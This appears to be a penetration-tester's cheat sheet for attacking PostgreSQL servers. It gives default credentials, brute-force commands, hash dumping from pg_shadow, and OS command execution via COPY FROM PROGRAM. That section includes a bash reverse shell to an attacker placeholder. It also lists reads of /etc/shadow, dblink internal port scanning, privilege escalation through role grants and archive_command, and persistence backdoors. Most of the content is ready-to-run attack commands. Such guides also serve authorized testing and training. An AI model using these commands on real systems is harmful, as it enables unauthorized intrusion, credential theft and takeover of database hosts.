

> 🏛️ [[🏛️ HOME]] · [[🗂️ ENUM_HUB]]

> [!TLDR]  
> **WHEN:** TCP **5432** open (or **5433** if 5432 is taken).  
> **FLOW:** CONNECT → ENUM (version · roles · privs · dbs · data) → check SUPERUSER / role memberships → RCE · file R/W · internal pivot → loot & privesc  
> **PRIMARY CHECKS:** default creds → `SELECT version()` → `current_setting('is_superuser')` → `pg_has_role(...)` → `COPY ... FROM PROGRAM`  
> **GOAL:** Dump the DB, read/write server files, run OS commands, pivot via `dblink`, escalate to superuser/host.

> [!warning] ⚖️ Managed clouds are locked down On **AWS RDS / GCP Cloud SQL / Azure** you're not a true superuser (`rds_superuser`, `cloudsqlsuperuser`) — `COPY FROM PROGRAM`, arbitrary file R/W and `CREATE EXTENSION` for untrusted langs are usually blocked. A `rdsadmin` database = AWS RDS.

---

## 🔑 01 — DEFAULT CREDENTIALS

```
postgres:postgres   ·   postgres:password   ·   postgres:1234   ·   postgres:<blank>
```

Common app roles to try: `postgres`, `admin`, `root`, plus any DB/app name you've seen.

## 🔌 02 — CONNECT

```bash
# interactive
psql -h <ip> -p 5432 -U postgres
PGPASSWORD='postgres' psql -h <ip> -U postgres -d postgres     # non-interactive
psql "postgresql://postgres:postgres@<ip>:5432/postgres"       # connection string

# one-off query without the prompt
PGPASSWORD='postgres' psql -h <ip> -U postgres -d postgres -c "SELECT version();"
```

At the `postgres=#` prompt: `\c <db>` switch DB · `\conninfo` who/where · `\!` run local shell · `\q` quit.

## 🔍 03 — POST-AUTH ENUMERATION

> [!example] Identity, privileges, layout — run these first

```sql
-- who / where / version
SELECT version();
SELECT current_user, session_user, current_database();
SELECT inet_server_addr(), inet_server_port();

-- superuser? and the three dangerous built-in roles
SELECT current_setting('is_superuser');
SELECT rolname, rolsuper, rolcreaterole, rolcreatedb, rolcanlogin,
       rolreplication, rolbypassrls FROM pg_roles ORDER BY rolsuper DESC;
SELECT pg_has_role(current_user,'pg_execute_server_program','USAGE') AS can_exec,
       pg_has_role(current_user,'pg_read_server_files','USAGE')     AS can_read,
       pg_has_role(current_user,'pg_write_server_files','USAGE')    AS can_write;

-- role memberships
SELECT r.rolname AS member, g.rolname AS member_of
FROM pg_auth_members m
JOIN pg_roles r ON m.member = r.oid
JOIN pg_roles g ON m.roleid = g.oid;
```

```sql
-- databases / schemas / tables / columns
\l                          -- or: SELECT datname FROM pg_database;
\dn+                        -- schemas
\dt *.*                     -- all tables, all schemas
\d "schema"."table"         -- describe a table
SELECT table_schema, table_name, column_name
FROM information_schema.columns ORDER BY 1,2;

-- read the goods
SELECT * FROM <schema>.<table> LIMIT 50;

-- grants you hold
\dp                         -- table privileges
SELECT * FROM information_schema.role_table_grants WHERE grantee = current_user;
```

```sql
-- credential material (needs privs)
SELECT usename, passwd FROM pg_shadow;          -- superuser view
SELECT rolname, rolpassword FROM pg_authid;     -- superuser catalog
-- hashes look like  md5<hex>  (MD5)  or  SCRAM-SHA-256$...

-- useful file locations + settings
SHOW data_directory;  SHOW config_file;  SHOW hba_file;
SELECT name, setting FROM pg_settings
WHERE name IN ('archive_command','ssl_passphrase_command',
               'session_preload_libraries','dynamic_library_path');
\dx                                              -- installed extensions
```

## 🛰️ 04 — NMAP & METASPLOIT

```bash
nmap -sV -p 5432,5433 <ip>
nmap -p 5432 --script=pgsql-brute,pgsql-databases,pgsql-info <ip>
```

> [!note]- Metasploit modules (expand)  
> **Scan:** `auxiliary/scanner/postgres/postgres_version` · `postgres_login` · `postgres_hashdump` · `postgres_schemadump` · `postgres_dbname_flag_injection`  
> **Admin/exploit:** `auxiliary/admin/postgres/postgres_readfile` · `exploit/multi/postgres/postgres_copy_from_program_cmd_exec` · `exploit/linux/postgres/postgres_payload` · `exploit/windows/postgres/postgres_payload`

## 💥 05 — BRUTE FORCE (mind lockouts / noise)

```bash
hydra -L users.txt -P pass.txt postgres://<ip>
medusa -h <ip> -u postgres -P pass.txt -M postgres
ncrack --user postgres -P pass.txt <ip>:5432
patator pgsql_login host=<ip> user=postgres password=FILE0 0=pass.txt -x ignore:fgrep='authentication failed'
nmap -p 5432 --script pgsql-brute <ip>
legba pgsql --username postgres --password pass.txt --target <ip>:5432
```

→ Full Legba reference: [[🗡️ Legba-Cheatsheet]] · Cracking the hashes: [[🐈 09_Hashcat]] (**mode 12** = Postgres MD5, **28600** = SCRAM-SHA-256)

## 🖥️ 06 — COMMAND EXECUTION — `COPY ... FROM PROGRAM`

> [!danger] CVE-2019-9193 — needs superuser **or** `pg_execute_server_program` PostgreSQL treats this as intended behaviour and won't "fix" it.

```sql
DROP TABLE IF EXISTS cmd_exec;
CREATE TABLE cmd_exec(cmd_output text);
COPY cmd_exec FROM PROGRAM 'id';          -- run any OS command
SELECT * FROM cmd_exec;                    -- read the output
DROP TABLE cmd_exec;
```

```sql
-- reverse shell (standard bash one-liner)
CREATE TABLE cmd_exec(cmd_output text);
COPY cmd_exec FROM PROGRAM 'bash -c "bash -i >& /dev/tcp/<ATTACKER>/443 0>&1"';
```

Metasploit equivalent: `exploit/multi/postgres/postgres_copy_from_program_cmd_exec`.

> [!forge] Other RCE routes
> 
> - **Shared library via `CREATE FUNCTION`** — load a compiled `.so`/`.dll` exposing a C function → native code exec (superuser). (Compile/host the lib yourself — not detailed here.)
> - **Untrusted procedural languages** — `CREATE EXTENSION plpythonu;` / `plperlu` then a function that runs `os.system(...)`. Needs the lang installed + superuser.

## 📂 07 — FILE READ / WRITE

```sql
-- READ (arbitrary paths need pg_read_server_files)
SELECT pg_read_file('/etc/passwd', 0, 1000000);
SELECT pg_read_binary_file('/etc/shadow');
SELECT pg_ls_dir('/var/lib/postgresql');
-- or into a table:
CREATE TABLE f(line text);  COPY f FROM '/etc/passwd';  SELECT * FROM f;

-- WRITE (needs pg_write_server_files)
COPY (SELECT 'pwned') TO '/tmp/proof.txt';
-- write an authorized_keys / webshell by selecting the content

-- BINARY in/out via large objects
SELECT lo_import('/etc/passwd', 1337);      -- read file into LO oid 1337
SELECT lo_get(1337);
SELECT lo_export(1337, '/tmp/out.bin');     -- write it back out
```

> [!tip] `COPY` mangles newlines/binary — prefer **large objects** (`lo_import`/`lo_export`) for binaries and `pg_read_binary_file` for reads.

## 🌉 08 — dblink (internal port scan & auth pivot)

```sql
CREATE EXTENSION IF NOT EXISTS dblink;
-- port scan an internal host — read the ERROR to infer state:
--   "invalid response"/auth error = OPEN · "Connection refused" = CLOSED · timeout = FILTERED
SELECT * FROM dblink_connect('host=10.0.0.5 port=22 user=x password=x dbname=x connect_timeout=3');

-- local-auth pivot: loop candidate passwords against 127.0.0.1 via dblink
-- (if pg_hba trusts local more than remote, this can bypass/brute local logins)
```

→ Then pivot the whole subnet: [[🗂️ PIVOT_HUB]]

## 🧗 09 — PRIVILEGE ESCALATION

> [!labyrinth] Paths off a non-superuser role
> 
> - **`CREATEROLE`** → grant yourself the dangerous roles, or reset non-superusers:
>     
>     ```sql
>     GRANT pg_execute_server_program TO current_user;
>     GRANT pg_read_server_files, pg_write_server_files TO current_user;
>     ALTER ROLE <victim> PASSWORD 'newpass';     -- hijack a non-superuser
>     ```
>     
> - **Config abuse (superuser + reload)** → run a command on reload:
>     
>     ```sql
>     ALTER SYSTEM SET archive_command = 'cp /etc/passwd /tmp/p; id > /tmp/x';
>     SELECT pg_reload_conf();     -- also: ssl_passphrase_command, session_preload_libraries
>     ```
>     
> - **`SECURITY DEFINER` functions** owned by a superuser that you can call/alter.
> - **Filenode editing** — with file write, patch `pg_authid`'s on-disk file to flip `rolsuper`.
> - Always read **`pg_hba.conf`** (`SHOW hba_file;`) for `trust`/`md5` weaknesses.

## 🧺 10 — POST-EXPLOITATION & LOOT

- **Creds on disk:** `~/.pgpass`, `~/.psql_history`, pgAdmin config (`pgadmin4.db` sqlite), app `.env`/config connection strings.
- **Crack what you dumped:** `pg_shadow`/`pg_authid` → Hashcat (MD5 `-m 12`, SCRAM `-m 28600`).
- **Persistence (authorized ops):** create a superuser role, a `SECURITY DEFINER` backdoor function, or a malicious extension — **log each and remove at the end**.
- **Cloud notes:** RDS/CloudSQL/Azure block the superuser-only tricks; focus on data exfil, in-DB creds, and IAM/metadata from the host instead.

---

## 🗺️ MENTAL MODEL

```text
POSTGRES 5432/5433
├── Creds ...... defaults · brute (legba/hydra/medusa/patator)
├── Enum ....... version · pg_roles · pg_has_role() · \l · \dt · pg_shadow · SHOW hba_file
├── Superuser / pg_execute_server_program?
│     yes → COPY FROM PROGRAM (RCE, CVE-2019-9193) · file R/W · lo_import
│     no  → CREATEROLE grant · config archive_command · SECURITY DEFINER · filenode edit
├── Pivot ...... dblink -> internal port scan / local auth -> PIVOT_HUB
└── Loot ....... pg_shadow hashes -> Hashcat · .pgpass · pgAdmin · app configs
```

---

> [!INFO] 🗂️ Navigation 🏛️ Home → [[🏛️ HOME]] · Section hub → [[🗂️ ENUM_HUB]] · Related → [[🛢️ 10_MSSQL]] · [[🐬 11_MySQL]] · [[🗡️ Legba-Cheatsheet]] · [[🐈 09_Hashcat]]